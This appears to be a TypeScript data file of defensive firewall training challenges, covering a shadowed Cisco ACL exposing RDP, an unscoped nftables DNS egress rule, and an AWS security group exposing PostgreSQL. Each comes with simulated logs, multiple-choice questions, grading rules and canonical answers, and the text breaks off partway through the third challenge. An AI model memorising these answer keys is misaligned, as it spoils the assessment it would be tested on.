import type { AcademyServerChallengeDefinition } from '../types';

export const FIREWALL_ACL_CHALLENGES: readonly AcademyServerChallengeDefinition[] = [
  {
    "challengeId": "fw-01",
    "incidentId": "INC-ACA-FW-01",
    "topicSlug": "firewall-acl-security",
    "orderInTopic": 1,
    "title": "Shadowed ACL Entry Exposing Internal RDP",
    "difficulty": "Easy",
    "severity": "High",
    "environment": "Cisco IOS-XE Perimeter Router (WAN Edge)",
    "estimatedMinutes": 10,
    "tags": [
      "cisco-ios-xe",
      "acl-ordering",
      "shadowing",
      "rdp"
    ],
    "learningObjectives": [
      "Evaluate top-down first-match ACL processing order on Cisco IOS-XE",
      "Correlate ACL hit counters and syslog connection events to spot shadowed deny statements",
      "Remediate over-permissive port rules safely without blocking legitimate site VPN traffic"
    ],
    "briefing": "SOC telemetry flagged external RDP authentication attempts targeting an internal finance an internal subnet behind perimeter router rtr-edge-01. The network team insists sequence 30 explicitly denies TCP port 3389 from untrusted sources, yet brute-force attempts continue.",
    "objective": "Inspect the WAN ingress ACL configuration and router traffic logs to identify the shadowed rule, exposed service port, and targeted internal CIDR block, then specify the exact Cisco IOS-XE command to remove the unsafe ACE.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "rtr-edge-01 Running ACL Config",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "rtr-edge-01",
        "content": "! Cisco IOS-XE 17.9.4a — Interface GigabitEthernet0/1 (WAN Ingress)\ninterface GigabitEthernet0/1\n description WAN Uplink to ISP\n ip address 198.51.100.2 255.255.255.252\n ip access-group WAN_INBOUND in\n!\nip access-list extended WAN_INBOUND\n 10 permit udp host 203.0.113.10 host 198.51.100.2 eq isakmp\n 12 permit udp host 203.0.113.10 host 198.51.100.2 eq non500-isakmp\n 15 permit tcp any 10.20.40.0 0.0.0.255 eq 3389 log\n 20 permit tcp host 203.0.113.50 host 198.51.100.2 eq 443\n 30 deny   tcp any any eq 3389 log\n 40 deny   ip any any log"
      },
      {
        "id": "ev-2",
        "label": "WAN_INBOUND ACL Hit Counters & Syslog",
        "category": "Firewall Logs",
        "formatHint": "syslog",
        "sourceDevice": "rtr-edge-01",
        "timezone": "UTC",
        "content": "Extended IP access list WAN_INBOUND\n    10 permit udp host 203.0.113.10 host 198.51.100.2 eq isakmp (1842 matches)\n    12 permit udp host 203.0.113.10 host 198.51.100.2 eq non500-isakmp (9410 matches)\n    15 permit tcp any 10.20.40.0 0.0.0.255 eq 3389 log (418 matches)\n    20 permit tcp host 203.0.113.50 host 198.51.100.2 eq 443 (1205 matches)\n    30 deny tcp any any eq 3389 log (0 matches)\n    40 deny ip any any log (9312 matches)\n\n2026-12-10T08:14:09Z rtr-edge-01 %SEC-6-IPACCESSLOGP: list WAN_INBOUND permitted tcp 192.0.2.88(54211) -> 10.20.40.15(3389), 1 packet\n2026-12-10T08:14:12Z rtr-edge-01 %SEC-6-IPACCESSLOGP: list WAN_INBOUND permitted tcp 192.0.2.88(54214) -> 10.20.40.22(3389), 1 packet"
      }
    ],
    "topology": null,
    "hints": [
      "Compare sequence 15 and sequence 30 inside WAN_INBOUND and notice which line actually records hit counters.",
      "Cisco IOS ACLs stop evaluating at the first matching entry; sequence 15 permits RDP before sequence 30 can deny it.",
      "To remediate without disrupting IPsec (seq 10/12) or HTTPS (seq 20), remove sequence 15 using \"no 15\" inside the extended ACL."
    ],
    "investigationFields": [
      {
        "id": "unsafe_rule",
        "label": "Permissive ACL Sequence Number",
        "prompt": "Which sequence number in WAN_INBOUND is shadowing the RDP deny rule?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "seq-15",
            "label": "Sequence 15"
          },
          {
            "id": "seq-10",
            "label": "Sequence 10"
          },
          {
            "id": "seq-20",
            "label": "Sequence 20"
          },
          {
            "id": "seq-30",
            "label": "Sequence 30"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "exposed_cidr",
        "label": "Exposed Internal Subnet",
        "prompt": "Select the internal CIDR block exposed by that permissive rule.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "cidr-10-20-40-0-24",
            "label": "10.20.40.0/24"
          },
          {
            "id": "cidr-198-51-100-0-30",
            "label": "198.51.100.0/30"
          },
          {
            "id": "cidr-203-0-113-0-24",
            "label": "203.0.113.0/24"
          },
          {
            "id": "cidr-192-0-2-0-24",
            "label": "192.0.2.0/24"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "exposed_service",
        "label": "Exposed Protocol & Port",
        "prompt": "Select the protocol and destination port exposed to the internet.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "port-tcp-3389",
            "label": "tcp/3389 (RDP)"
          },
          {
            "id": "port-tcp-22",
            "label": "tcp/22 (SSH)"
          },
          {
            "id": "port-tcp-443",
            "label": "tcp/443 (HTTPS)"
          },
          {
            "id": "port-udp-3389",
            "label": "udp/3389"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "remediation_cmd",
        "label": "Safe IOS-XE Remediation Command",
        "prompt": "Select the IOS-XE extended ACL sub-command to remove only the unsafe entry.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "cmd-no-15",
            "label": "no 15"
          },
          {
            "id": "cmd-no-30",
            "label": "no 30"
          },
          {
            "id": "cmd-no-acl",
            "label": "no ip access-list extended WAN_INBOUND"
          },
          {
            "id": "cmd-permit-any",
            "label": "15 permit ip any any"
          }
        ],
        "expectedSelectionCount": 1
      }
    ],
    "gradingRules": [
      {
        "fieldId": "unsafe_rule",
        "canonicalAnswer": "seq-15",
        "optionExplanations": {
          "seq-15": "Sequence 15 sits above sequence 30 and permits inbound TCP/3389 to `10.20.40.0/24`, recording 418 hits and shadowing the deny rule.",
          "seq-10": "Sequence 10 permits authorized web/management traffic and does not shadow the RDP deny rule.",
          "seq-20": "Sequence 20 does not permit external TCP/3389 to `10.20.40.0/24`.",
          "seq-30": "Sequence 30 is the intended RDP deny rule that was shadowed and recorded zero matches."
        },
        "missedGuidance": "Review the hit counts in WAN_INBOUND to identify which line permits tcp/3389.",
        "correctFeedback": "Sequence 15 correctly identified as the first-match culprit."
      },
      {
        "fieldId": "exposed_cidr",
        "canonicalAnswer": "cidr-10-20-40-0-24",
        "optionExplanations": {
          "cidr-10-20-40-0-24": "Sequence 15 targets `10.20.40.0 0.0.0.255` (`10.20.40.0/24`), matching internal hosts `10.20.40.15` and `10.20.40.22` in the hit logs.",
          "cidr-198-51-100-0-30": "`198.51.100.2/30` is the WAN transit link on `GigabitEthernet0/1`, not the exposed internal subnet.",
          "cidr-203-0-113-0-24": "`203.0.113.x` addresses are external partner/public IPs, not the exposed internal subnet.",
          "cidr-192-0-2-0-24": "`192.0.2.88` is the external scanner probing RDP, not an internal subnet."
        },
        "missedGuidance": "Convert wildcard 0.0.0.255 on 10.20.40.0 to CIDR notation.",
        "correctFeedback": "Internal finance subnet 10.20.40.0/24 verified."
      },
      {
        "fieldId": "exposed_service",
        "canonicalAnswer": "port-tcp-3389",
        "optionExplanations": {
          "port-tcp-3389": "Sequence 15 and the ACL logs confirm external scanner `192.0.2.88` reached internal hosts on `tcp/3389` (RDP).",
          "port-tcp-22": "TCP/22 (SSH) is not the service shadowed by sequence 15.",
          "port-tcp-443": "HTTPS (`tcp/443`) is not the exposed remote desktop service in the logs.",
          "port-udp-3389": "Sequence 15 explicitly matched TCP port 3389, not UDP."
        },
        "missedGuidance": "Re-examine the evidence artifacts and specify both the transport protocol and port number (e.g., tcp/<port> or udp/<port>).",
        "correctFeedback": "Exposed service tcp/3389 confirmed."
      },
      {
        "fieldId": "remediation_cmd",
        "canonicalAnswer": "cmd-no-15",
        "optionExplanations": {
          "cmd-no-15": "Inside `ip access-list extended WAN_INBOUND`, `no 15` surgically deletes the shadowing permit entry so sequence 30 enforces RDP denial.",
          "cmd-no-30": "Deleting sequence 30 removes the RDP deny rule while leaving sequence 15 exposing `10.20.40.0/24`.",
          "cmd-no-acl": "Deleting the entire `WAN_INBOUND` ACL drops all perimeter filtering rather than removing just the unsafe rule.",
          "cmd-permit-any": "Replacing sequence 15 with `permit ip any any` exposes every port and host on the network."
        },
        "missedGuidance": "Remove only sequence 15 inside ip access-list extended WAN_INBOUND without tearing down the whole ACL or interface.",
        "correctFeedback": "Safe surgical removal of sequence 15 confirmed."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "unsafe_rule": "seq-15",
        "exposed_cidr": "cidr-10-20-40-0-24",
        "exposed_service": "port-tcp-3389",
        "remediation_cmd": "cmd-no-15"
      },
      "incidentSummary": "An undocumented permit rule at sequence 15 in WAN_INBOUND permitted TCP/3389 from any source to 10.20.40.0/24, completely shadowing sequence 30.",
      "rootCause": "Cisco IOS-XE processes extended ACL entries sequentially top-down and exits on first match. Because sequence 15 preceded sequence 30, external scanner 192.0.2.88 matched sequence 15 (418 matches) while sequence 30 recorded 0 matches.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "rtr-edge-01 Running ACL Config",
          "finding": "Line \"15 permit tcp any 10.20.40.0 0.0.0.255 eq 3389 log\" precedes sequence 30.",
          "supportsConclusion": "Explains why sequence 30 never filters inbound RDP."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "WAN_INBOUND ACL Hit Counters & Syslog",
          "finding": "Sequence 15 accrued 418 matches and permitted 192.0.2.88 -> 10.20.40.15(3389), while sequence 30 had 0 matches.",
          "supportsConclusion": "Proves active exploitation of the shadowed ACL rule."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect Gi0/1 inbound policy WAN_INBOUND in ev-1 and note top-down sequence ordering (10, 12, 15, 20, 30, 40).",
        "Observe that sequence 15 uses source \"any\" to 10.20.40.0 0.0.0.255 on eq 3389.",
        "Cross-check ev-2 hit counts: seq 15 shows 418 hits while seq 30 (deny tcp any any eq 3389) stays at 0.",
        "Remove seq 15 in ACL configuration mode while leaving IPsec (10, 12) and HTTPS (20) intact."
      ],
      "containmentSteps": [
        "Enter ACL config mode on rtr-edge-01 (`ip access-list extended WAN_INBOUND`) and execute `no 15`.",
        "Audit 10.20.40.15 and 10.20.40.22 Windows Security Event Logs (Event ID 4624/4625) for successful logons from 192.0.2.88."
      ],
      "remediationSteps": [
        "Remove sequence 15 (`no 15`) so external RDP hits sequence 30 and is dropped.",
        "Require administrators to connect over the site-to-site IPsec VPN before accessing 10.20.40.0/24 over RDP."
      ],
      "verificationSteps": [
        "Run `show access-lists WAN_INBOUND` and verify sequence 15 is absent and sequence 30 increments on blocked probes.",
        "Run `show ip nat translations` / external port scan to confirm tcp/3389 times out."
      ],
      "keyTakeaways": [
        "ACL processing stops on the first matching ACE; a broad permit above a deny always wins.",
        "Zero hit counts on an explicit deny statement often indicates upstream shadowing."
      ],
      "mitreTechniques": [
        "T1133 - External Remote Services",
        "T1021.001 - Remote Desktop Protocol"
      ],
      "references": [
        {
          "title": "NIST SP 800-41 Rev. 1 — Guidelines on Firewalls and Firewall Policy",
          "identifier": "NIST-800-41r1"
        },
        {
          "title": "Cisco IOS-XE Security Configuration Guide — IP Access Lists",
          "identifier": "CISCO-ACL-OO"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "fw-02",
    "incidentId": "INC-ACA-FW-02",
    "topicSlug": "firewall-acl-security",
    "orderInTopic": 2,
    "title": "Direct External DNS Egress Bypassing Internal Resolvers",
    "difficulty": "Easy",
    "severity": "Medium",
    "environment": "Linux Egress Gateway (nftables)",
    "estimatedMinutes": 10,
    "tags": [
      "nftables",
      "egress-filtering",
      "dns-exfiltration",
      "linux-firewall"
    ],
    "learningObjectives": [
      "Audit Linux nftables egress forward chains for overly broad destination rules",
      "Identify unauthorized outbound DNS destinations bypassing internal resolvers",
      "Scope egress DNS rules strictly to designated recursive resolvers"
    ],
    "briefing": "Threat hunting flagged anomalous base32-encoded TXT queries leaving the Build Servers VLAN (10.30.12.0/24). Policy requires all hosts to resolve DNS strictly through internal DNS forwarder 10.10.2.53, yet egress gateway fw-egress-01 is forwarding DNS packets straight to external internet hosts.",
    "objective": "Review the nftables ruleset and conntrack/netfilter drop/accept logs to pinpoint the external DNS destination, the internal source host querying it, and the overly permissive egress chain rule.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "fw-egress-01 nftables Forward Policy",
        "category": "Firewall Policy",
        "formatHint": "config",
        "sourceDevice": "fw-egress-01",
        "content": "table inet filter {\n  chain forward {\n    type filter hook forward priority 0; policy drop;\n    ct state established,related accept\n    iifname \"eth1\" ip saddr 10.30.12.0/24 oifname \"eth0\" tcp dport 443 accept comment \"allow-https-updates\"\n    iifname \"eth1\" ip saddr 10.30.12.0/24 oifname \"eth0\" udp dport 53 accept comment \"temp-dns-fix-ticket-409\"\n    iifname \"eth1\" ip saddr 10.30.12.0/24 ip daddr 10.10.2.53 udp dport 53 accept comment \"internal-dns-policy\"\n    log prefix \"NFT_FWD_DROP: \" drop\n  }\n}"
      },
      {
        "id": "ev-2",
        "label": "fw-egress-01 Outbound DNS Telemetry",
        "category": "Network Flow Log",
        "formatHint": "syslog",
        "sourceDevice": "fw-egress-01",
        "timezone": "UTC",
        "content": "2026-12-10T11:02:14Z SRC=10.30.12.19 DST=10.10.2.53 PROTO=UDP SPT=51422 DPT=53 LEN=68 RULE=temp-dns-fix-ticket-409\n2026-12-10T11:02:19Z SRC=10.30.12.44 DST=198.51.100.77 PROTO=UDP SPT=49811 DPT=53 LEN=214 RULE=temp-dns-fix-ticket-409 QTYPE=TXT QNAME=a9f8c2e1.c2-drop.invalid\n2026-12-10T11:02:21Z SRC=10.30.12.44 DST=198.51.100.77 PROTO=UDP SPT=49812 DPT=53 LEN=228 RULE=temp-dns-fix-ticket-409 QTYPE=TXT QNAME=7d04b9c3.c2-drop.invalid"
      }
    ],
    "topology": null,
    "hints": [
      "Look at the two UDP port 53 rules in nftables chain forward and compare their destination IP restrictions.",
      "Rule \"temp-dns-fix-ticket-409\" omits \"ip daddr 10.10.2.53\" and permits UDP/53 out eth0 (WAN) to any destination.",
      "Verify which internal source IP in ev-2 is sending large TXT queries to an external RFC 5737 IP instead of 10.10.2.53."
    ],
    "investigationFields": [
      {
        "id": "source_host",
        "label": "Internal Host Sending External DNS Queries",
        "prompt": "Which internal host IP is sending suspicious DNS queries directly to the external server?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "src-10-30-12-44",
            "label": "10.30.12.44"
          },
          {
            "id": "src-10-30-12-19",
            "label": "10.30.12.19"
          },
          {
            "id": "src-10-10-2-53",
            "label": "10.10.2.53"
          },
          {
            "id": "src-198-51-100-77",
            "label": "198.51.100.77"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "external_dest",
        "label": "Unauthorized External DNS Destination",
        "prompt": "Which external IP address is receiving the bypassed DNS traffic?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "dst-198-51-100-77",
            "label": "198.51.100.77"
          },
          {
            "id": "dst-10-10-2-53",
            "label": "10.10.2.53"
          },
          {
            "id": "dst-10-30-12-44",
            "label": "10.30.12.44"
          },
          {
            "id": "dst-203-0-113-84",
            "label": "203.0.113.84"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "bypassed_port",
        "label": "Bypassed Protocol & Port",
        "prompt": "Select the protocol and port used by the bypassed egress traffic.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "port-udp-53",
            "label": "udp/53"
          },
          {
            "id": "port-tcp-443",
            "label": "tcp/443"
          },
          {
            "id": "port-tcp-853",
            "label": "tcp/853"
          },
          {
            "id": "port-udp-123",
            "label": "udp/123"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "root_cause_fix",
        "label": "Required Firewall Remediation",
        "prompt": "What exact firewall change restores DNS policy compliance without breaking internal resolution?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "remove_unscoped_wan_dns",
            "label": "Delete rule \"temp-dns-fix-ticket-409\" so only DNS traffic to internal resolver 10.10.2.53 is permitted"
          },
          {
            "id": "change_policy_accept",
            "label": "Change forward chain default policy from drop to accept"
          },
          {
            "id": "block_internal_dns",
            "label": "Remove the internal-dns-policy rule pointing to 10.10.2.53"
          },
          {
            "id": "disable_conntrack",
            "label": "Remove ct state established,related accept from the forward chain"
          }
        ],
        "expectedSelectionCount": 1
      }
    ],
    "gradingRules": [
      {
        "fieldId": "source_host",
        "canonicalAnswer": "src-10-30-12-44",
        "optionExplanations": {
          "src-10-30-12-44": "The outbound DNS telemetry shows `10.30.12.44` bypassing internal resolvers and sending queries directly to `198.51.100.77`.",
          "src-10-30-12-19": "`10.30.12.19` is querying the authorized internal resolver `10.10.2.53` as expected.",
          "src-10-10-2-53": "`10.10.2.53` is the authorized internal DNS resolver, not the offending workstation.",
          "src-198-51-100-77": "`198.51.100.77` is the external destination server, not the internal source host."
        },
        "missedGuidance": "Check SRC= in ev-2 for the host querying an external IP with QTYPE=TXT."
      },
      {
        "fieldId": "external_dest",
        "canonicalAnswer": "dst-198-51-100-77",
        "optionExplanations": {
          "dst-198-51-100-77": "Outbound DNS telemetry shows `10.30.12.44` transmitting UDP/53 queries directly to external IP `198.51.100.77`.",
          "dst-10-10-2-53": "`10.10.2.53` is the approved internal DNS server.",
          "dst-10-30-12-44": "`10.30.12.44` is the internal host sourcing the queries.",
          "dst-203-0-113-84": "`203.0.113.84` does not appear in `fw-egress-01` telemetry."
        },
        "missedGuidance": "Check DST= in ev-2 for the destination that is not internal resolver 10.10.2.53."
      },
      {
        "fieldId": "bypassed_port",
        "canonicalAnswer": "port-udp-53",
        "optionExplanations": {
          "port-udp-53": "Both the nftables rule (`udp dport 53`) and outbound telemetry confirm the bypass occurred over `udp/53`.",
          "port-tcp-443": "HTTPS (`tcp/443`) was not the rule matched by `temp-dns-fix-ticket-409`.",
          "port-tcp-853": "DNS-over-TLS (`tcp/853`) was not permitted by the temporary rule.",
          "port-udp-123": "UDP/123 is NTP, not DNS."
        },
        "missedGuidance": "Identify the transport protocol and destination port (DPT=53)."
      },
      {
        "fieldId": "root_cause_fix",
        "canonicalAnswer": "remove_unscoped_wan_dns",
        "optionExplanations": {
          "remove_unscoped_wan_dns": "Deleting `temp-dns-fix-ticket-409` leaves the policy allowing DNS strictly to `10.10.2.53` while default-dropping direct external UDP/53.",
          "change_policy_accept": "Changing the default forward policy to `accept` opens all outbound ports to the internet.",
          "block_internal_dns": "Removing the `10.10.2.53` allow rule breaks legitimate internal DNS while leaving direct external DNS open.",
          "disable_conntrack": "Removing `ct state established,related accept` breaks return packets for all legitimate stateful sessions."
        },
        "missedGuidance": "Keep internal resolver rule intact while removing the temporary WAN egress permit."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "source_host": "src-10-30-12-44",
        "external_dest": "dst-198-51-100-77",
        "bypassed_port": "port-udp-53",
        "root_cause_fix": "remove_unscoped_wan_dns"
      },
      "incidentSummary": "A leftover temporary nftables egress rule (temp-dns-fix-ticket-409) lacked an ip daddr restriction, allowing build host 10.30.12.44 to send UDP/53 TXT queries directly to external host 198.51.100.77.",
      "rootCause": "In table inet filter chain forward, the rule allowing oifname \"eth0\" udp dport 53 preceded and bypassed the intended policy restricting DNS exclusively to 10.10.2.53.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "fw-egress-01 nftables Forward Policy",
          "finding": "Rule temp-dns-fix-ticket-409 allows udp dport 53 out eth0 without destination IP scoping.",
          "supportsConclusion": "Directly violates the internal-resolver-only architecture."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "fw-egress-01 Outbound DNS Telemetry",
          "finding": "Host 10.30.12.44 sent long TXT queries to 198.51.100.77:53 matching temp-dns-fix-ticket-409.",
          "supportsConclusion": "Confirms active DNS egress bypass and potential C2/exfiltration."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect chain forward in ev-1; notice policy drop is followed by two UDP/53 rules.",
        "Confirm rule temp-dns-fix-ticket-409 outputs to WAN interface eth0 with no ip daddr filter.",
        "Trace ev-2 flows showing 10.30.12.44 communicating with external 198.51.100.77 over UDP/53.",
        "Delete the temporary rule so only DNS to 10.10.2.53 remains permitted."
      ],
      "containmentSteps": [
        "Isolate 10.30.12.44 from build pipeline credentials and inspect active processes.",
        "Delete the rule tagged temp-dns-fix-ticket-409 from nftables immediately."
      ],
      "remediationSteps": [
        "Remove the unscoped eth0 udp dport 53 accept rule and enforce explicit destination 10.10.2.53.",
        "Add TCP/53 and DoT/DoH (tcp/853) egress drop logging to detect fallback exfiltration channels."
      ],
      "verificationSteps": [
        "Run `nft list chain inet filter forward` to confirm only 10.10.2.53 is allowed on port 53.",
        "Test `dig @198.51.100.77 example.invalid` from 10.30.12.0/24 and verify NFT_FWD_DROP logs the blocked packet."
      ],
      "keyTakeaways": [
        "Temporary troubleshooting rules in production firewalls must carry expiry controls and strict destination scoping.",
        "Direct outbound DNS egress defeats recursive DNS sinkholing and inspection."
      ],
      "mitreTechniques": [
        "T1048.003 - Exfiltration Over Alternative Protocol: DNS",
        "T1071.004 - Application Layer Protocol: DNS"
      ],
      "references": [
        {
          "title": "NIST SP 800-41 Rev. 1 — Egress Filtering Controls",
          "identifier": "NIST-800-41r1"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "fw-03",
    "incidentId": "INC-ACA-FW-03",
    "topicSlug": "firewall-acl-security",
    "orderInTopic": 3,
    "title": "Cloud Security Group Exposing PostgreSQL to the Internet",
    "difficulty": "Easy",
    "severity": "Critical",
    "environment": "AWS VPC Production Database Tier",
    "estimatedMinutes": 10,
    "tags": [
      "aws-security-group",
      "vpc-flow-logs",
      "postgresql",
      "cloud-acl"
    ],
    "learningObjectives": [
      "Audit cloud Security Group ingress JSON definitions for 0.0.0.0/0 exposure",
      "Correlate VPC Flow Logs with Security Group rules to confirm unauthorized external access",
      "Restrict database ingress strictly to the application tier subnet"
    ],
    "briefing": "PostgreSQL authentication failure alerts spiked on prod-pg-01 (10.42.20.15). The database resides in a subnet intended to accept connections only from the Application Tier subnet, yet external IP addresses are reaching TCP port 5432.",
    "objective": "Analyze the AWS Security Group policy JSON, subnet routing summary, and VPC Flow Logs to identify the exposed security group, attacker IP, and authorized application tier CIDR needed for remediation.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "sg-0f81db22 Security Group Policy (JSON)",
        "category": "Cloud Firewall Policy",
        "formatHint": "json",
        "sourceDevice": "aws-vpc-prod",
        "content": "{\n  \"GroupId\": \"sg-0f81db22\",\n  \"GroupName\": \"prod-postgres-sg\",\n  \"VpcId\": \"vpc-091a77c2\",\n  \"IpPermissions\": [\n    {\n      \"IpProtocol\": \"tcp\",\n      \"FromPort\": 5432,\n      \"ToPort\": 5432,\n      \"IpRanges\": [\n        {\n          \"CidrIp\": \"10.42.10.0/24\",\n          \"Description\": \"App-Tier-Subnets\"\n        },\n        {\n          \"CidrIp\": \"0.0.0.0/0\",\n          \"Description\": \"DB-migration-hotfix\"\n        }\n      ]\n    }\n  ]\n}"
      },
      {
        "id": "ev-2",
        "label": "VPC Subnet Allocation Table",
        "category": "Network Architecture",
        "formatHint": "table",
        "sourceDevice": "aws-vpc-prod",
        "content": "SubnetId        | CIDR           | Tier        | Route Table Target\nsubnet-app-01a  | 10.42.10.0/24  | Application | nat-gw-01 / local\nsubnet-db-01a   | 10.42.20.0/24  | Database    | igw-01b (legacy IGW attached)\nsubnet-adm-01a  | 10.42.30.0/24  | Bastion     | local"
      },
      {
        "id": "ev-3",
        "label": "VPC Flow Logs (eni-0d44a91 on prod-pg-01)",
        "category": "Network Flow Log",
        "formatHint": "syslog",
        "sourceDevice": "eni-0d44a91",
        "timezone": "UTC",
        "content": "2 123456789012 eni-0d44a91 10.42.10.22 10.42.20.15 41890 5432 6 18 2400 1765363200 1765363210 ACCEPT OK\n2 123456789012 eni-0d44a91 203.0.113.84 10.42.20.15 58102 5432 6 42 5890 1765363215 1765363245 ACCEPT OK\n2 123456789012 eni-0d44a91 203.0.113.84 10.42.20.15 58109 5432 6 39 5410 1765363246 1765363275 ACCEPT OK"
      }
    ],
    "topology": null,
    "hints": [
      "Inspect IpRanges inside ev-1 for a rule allowing all IPv4 addresses on port 5432.",
      "Check ev-3 VPC Flow Logs for ACCEPT traffic arriving from outside the internal 10.42.10.0/24 app subnet.",
      "Removing 0.0.0.0/0 from sg-0f81db22 leaves 10.42.10.0/24 operational; additionally, database subnets should not retain an IGW route."
    ],
    "investigationFields": [
      {
        "id": "external_ip",
        "label": "External Source IP Reaching PostgreSQL",
        "prompt": "Identify the external IPv4 address permitted by the misconfigured Security Group.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "ext-203-0-113-84",
            "label": "203.0.113.84"
          },
          {
            "id": "ext-10-42-10-22",
            "label": "10.42.10.22"
          },
          {
            "id": "ext-10-42-20-15",
            "label": "10.42.20.15"
          },
          {
            "id": "ext-198-51-100-77",
            "label": "198.51.100.77"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "exposed_port",
        "label": "Exposed Database Port & Protocol",
        "prompt": "Select the exposed database protocol and port.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "db-tcp-5432",
            "label": "tcp/5432 (PostgreSQL)"
          },
          {
            "id": "db-tcp-3306",
            "label": "tcp/3306 (MySQL)"
          },
          {
            "id": "db-tcp-1433",
            "label": "tcp/1433 (MSSQL)"
          },
          {
            "id": "db-tcp-22",
            "label": "tcp/22 (SSH)"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "allowed_cidr",
        "label": "Authorized Application Tier CIDR",
        "prompt": "Which CIDR block should remain permitted on sg-0f81db22 after remediation?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "cidr-10-42-10-0-24",
            "label": "10.42.10.0/24"
          },
          {
            "id": "cidr-0-0-0-0-0",
            "label": "0.0.0.0/0"
          },
          {
            "id": "cidr-10-42-30-0-24",
            "label": "10.42.30.0/24"
          },
          {
            "id": "cidr-10-42-20-0-24",
            "label": "10.42.20.0/24"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "evidence_artifact",
        "label": "Artifact Proving Accepted External Connections",
        "prompt": "Select the evidence artifact proving `ACCEPT OK` flow records from the external host.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "art-ev-3",
            "label": "VPC Flow Logs (eni-0d44a91 on prod-pg-01)"
          },
          {
            "id": "art-ev-1",
            "label": "sg-0f81db22 Security Group Policy (JSON)"
          },
          {
            "id": "art-ev-2",
            "label": "VPC Subnet Allocation Table"
          },
          {
            "id": "art-none",
            "label": "No evidence artifact records accepted flows"
          }
        ],
        "expectedSelectionCount": 1
      }
    ],
    "gradingRules": [
      {
        "fieldId": "external_ip",
        "canonicalAnswer": "ext-203-0-113-84",
        "optionExplanations": {
          "ext-203-0-113-84": "The VPC Flow Logs on `eni-0d44a91` show `ACCEPT OK` connections from external IP `203.0.113.84` to PostgreSQL.",
          "ext-10-42-10-22": "`10.42.10.22` is an authorized internal application-tier host.",
          "ext-10-42-20-15": "`10.42.20.15` is `prod-pg-01` itself (the destination database host), not the external source.",
          "ext-198-51-100-77": "`198.51.100.77` does not appear in the VPC Flow Logs."
        },
        "missedGuidance": "Examine the source IP column in ev-3 VPC Flow Logs for non-RFC1918 traffic."
      },
      {
        "fieldId": "exposed_port",
        "canonicalAnswer": "db-tcp-5432",
        "optionExplanations": {
          "db-tcp-5432": "Security group `sg-0f81db22` exposed `tcp/5432` to `0.0.0.0/0`, matching the accepted flows to `prod-pg-01`.",
          "db-tcp-3306": "TCP/3306 (MySQL) is not opened in `sg-0f81db22` or shown in flow logs.",
          "db-tcp-1433": "TCP/1433 (MSSQL) is not configured on `prod-pg-01`.",
          "db-tcp-22": "SSH (`tcp/22`) was not the exposed PostgreSQL service port."
        },
        "missedGuidance": "PostgreSQL runs on TCP port 5432 (protocol number 6 in VPC flow logs)."
      },
      {
        "fieldId": "allowed_cidr",
        "canonicalAnswer": "cidr-10-42-10-0-24",
        "optionExplanations": {
          "cidr-10-42-10-0-24": "The VPC subnet allocation table identifies `10.42.10.0/24` as the authorized Application Tier that requires PostgreSQL access.",
          "cidr-0-0-0-0-0": "`0.0.0.0/0` is the temporary migration rule exposing PostgreSQL to the entire internet and must be removed.",
          "cidr-10-42-30-0-24": "`10.42.30.0/24` is not the authorized application tier in the subnet table.",
          "cidr-10-42-20-0-24": "`10.42.20.0/24` is the database subnet itself rather than the client application tier."
        },
        "missedGuidance": "Refer to ev-1 and ev-2 for the Application tier subnet CIDR."
      },
      {
        "fieldId": "evidence_artifact",
        "canonicalAnswer": "art-ev-3",
        "optionExplanations": {
          "art-ev-3": "The VPC Flow Logs on `eni-0d44a91` directly contain the `ACCEPT OK` entries for `203.0.113.84 -> 10.42.20.15:5432`.",
          "art-ev-1": "The Security Group JSON shows the misconfigured rule (`0.0.0.0/0`) but does not record live network flow acceptances.",
          "art-ev-2": "The VPC Subnet Allocation Table maps CIDRs to tiers and contains no traffic flow logs.",
          "art-none": "The VPC Flow Logs artifact explicitly records the accepted external connections."
        },
        "missedGuidance": "Reference the evidence artifact containing the ACCEPT OK flow logs."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "external_ip": "ext-203-0-113-84",
        "exposed_port": "db-tcp-5432",
        "allowed_cidr": "cidr-10-42-10-0-24",
        "evidence_artifact": "art-ev-3"
      },
